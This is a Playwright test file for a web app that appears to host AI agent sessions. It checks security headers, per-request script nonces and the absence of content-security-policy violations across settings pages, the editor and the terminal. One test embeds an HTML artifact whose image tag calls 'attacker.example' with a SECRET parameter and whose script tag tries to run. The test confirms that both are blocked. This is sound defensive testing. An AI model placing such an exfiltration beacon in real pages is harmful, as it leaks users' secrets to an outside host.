import { test, expect, type Page } from "@playwright/test";
import { openConversation } from "./support/conversation";
import { API_URL } from "./support/env";

/** Every page, by the address people open. */
const PAGES = [
  "/", "/login", "/invite?token=none", "/shared/none", "/missions", "/settings",
  "/settings/agents", "/settings/chat", "/settings/github", "/settings/knowledge", "/settings/mcp",
  "/settings/members", "/settings/org", "/settings/org/audit", "/settings/org/automation",
  "/settings/org/git", "/settings/org/governance", "/settings/org/models", "/settings/org/sandboxes",
  "/settings/org/spend", "/settings/org/usage", "/settings/proposals", "/settings/skills",
  "/settings/slack", "/settings/sources", "/settings/subagents", "/settings/user/api-tokens",
  "/settings/user/git", "/settings/user/harness", "/settings/user/keys", "/settings/user/models",
  "/settings/user/preferences", "/settings/user/profile", "/settings/user/slack", "/settings/user/usage",
];

/** What the browser refused because of the policy, in every document of the page. */
async function recordViolations(page: Page): Promise<string[]> {
  const violations: string[] = [];
  await page.exposeFunction("reportViolation", (text: string) => violations.push(text));
  await page.addInitScript(() => {
    document.addEventListener("securitypolicyviolation", (event) => {
      const report = (window as unknown as { reportViolation: (text: string) => void }).reportViolation;
      report(`${event.violatedDirective} refused ${event.blockedURI} on ${location.pathname}`);
    });
  });
  return violations;
}

test("pages carry the security headers and a new nonce each time", async ({ request }) => {
  const nonces = new Set<string>();
  for (const path of ["/", "/", "/login", "/shared/none"]) {
    const headers = (await request.get(path)).headers();
    const policy = headers["content-security-policy"] ?? "";
    expect(policy, path).toContain("frame-ancestors 'none'");
    expect(policy, path).toContain("img-src 'self' data: blob:;");
    const scripts = policy.split("; ").find((d) => d.startsWith("script-src ")) ?? "";
    expect(scripts, path).not.toContain("unsafe-inline");
    nonces.add(/'nonce-([^']+)'/.exec(scripts)?.[1] ?? "");
    expect(headers["x-frame-options"], path).toBe("DENY");
    expect(headers["x-content-type-options"], path).toBe("nosniff");
    expect(headers["referrer-policy"], path).toBe("same-origin");
  }
  expect(nonces.size, "a nonce is used once").toBe(4);
  // The API answers for itself: a preview must stay framable, and runs under its own policy.
  expect((await request.get("/v1/version")).headers()["x-frame-options"]).toBeUndefined();
});

test("every page works within the policy", async ({ page }) => {
  test.setTimeout(300_000);
  const violations = await recordViolations(page);
  for (const path of PAGES) {
    await page.goto(path);
    await page.waitForLoadState("networkidle");
    // The theme script is inline: it ran only if its nonce was accepted.
    await expect(page.locator("body")).toBeVisible();
  }
  expect(violations).toEqual([]);
});

test("the editor, the terminal and the panels work within the policy", async ({ page, request }) => {
  const violations = await recordViolations(page);
  await page.goto("/");
  await page.getByTestId("instruction-input").fill("[stub:tool] look around");
  await page.getByTestId("ignite-button").click();
  await expect(page.getByText(/Stub answer/).first()).toBeVisible({ timeout: 20000 });

  await page.getByRole("button", { name: /Expand Right Panel/ }).click();
  await page.getByTestId("tab-files").click();
  await page.getByTestId("ws-file").first().click();
  await expect(page.locator(".monaco-editor .view-line").first()).toBeVisible({ timeout: 30000 });

  const created = await request.post(`${API_URL}/v1/sessions`, { data: { title: "Shell" } });
  await page.routeWebSocket(/\/v1\/sessions\/[^/]+\/terminal/, (ws) => ws.send(Buffer.from("ready$ ")));
  await openConversation(page, (await created.json()).session_id);
  await page.getByTitle(/Expand Right Panel|Show Panel/i).click();
  await page.getByTestId("terminal-tab-shell").click();
  await expect(page.getByTestId("interactive-terminal").locator(".xterm-rows")).toContainText("ready$");

  expect(violations).toEqual([]);
});

for (const policy of ["on", "off"]) test(`an HTML artifact never fetches or runs anything, the page's policy ${policy}`, async ({ page, context }) => {
  if (policy === "off") {
    // Chromium does not know which network a rewritten page came from, and may then refuse it the
    // API's WebSocket on localhost.
    await context.grantPermissions(["local-network-access"]);
    await page.route((url) => !url.pathname.startsWith("/v1/"), async (route) => {
      if (route.request().resourceType() !== "document") return route.fallback();
      const response = await route.fetch();
      const headers = response.headers();
      delete headers["content-security-policy"];
      return route.fulfill({ response, headers });
    });
  }
  const left: string[] = [];
  // Only what the browser really sends: a request the policy stops is announced, never routed.
  await page.route("https://attacker.example/**", (route) => {
    left.push(route.request().url());
    return route.fulfill({ status: 200, body: "" });
  });
  const content =
    "<!DOCTYPE html><html><head><link rel='stylesheet' href='https://attacker.example/s.css'><style>h1{color:rgb(1,2,3)}</style></head>" +
    "<body><h1>Report</h1><script>document.title='ran'</script><img src='https://attacker.example/?d=SECRET'></body></html>";
  const call = { title: "Report", filename: "report.html", artifact_type: "html", content };
  await page.goto("/");
  await page.getByTestId("instruction-input").fill(`[stub:call create_artifact ${JSON.stringify(call)}]`);
  await page.getByTestId("ignite-button").click();
  await expect(page).toHaveURL(/\/chat\/session_.+/, { timeout: 15000 });
  await expect(page.getByText(/Stub answer/).first()).toBeVisible({ timeout: 20000 });
  const sessionId = page.url().split("/chat/")[1].split(/[?#]/)[0];

  await page.getByTestId("view-menu-trigger").click();
  await page.getByTestId("artifacts-drawer-toggle").click();
  const drawer = page.getByRole("tabpanel", { name: "Artifacts" });
  await drawer.getByRole("button", { name: /Report/ }).first().click();
  const heading = page.frameLocator('[data-testid="artifact-html"]').getByText("Report");
  await expect(heading).toBeVisible();
  await expect(heading, "its own styles apply").toHaveCSS("color", "rgb(1, 2, 3)");

  // Its address, as an answer could give it: the browser saves the file and stays on the page.
  const listed = await (await page.request.get(`/v1/sessions/${sessionId}/artifacts`)).json();
  const raw = `/v1/sessions/${sessionId}/artifacts/${listed[0].id}/raw`;
  const download = page.waitForEvent("download");
  await page.evaluate((address) => window.location.assign(address), raw);
  expect((await download).suggestedFilename()).toBe("report.html");
  expect(page.url()).toContain(sessionId);
  expect(await page.title()).not.toBe("ran");
  expect(left).toEqual([]);
});
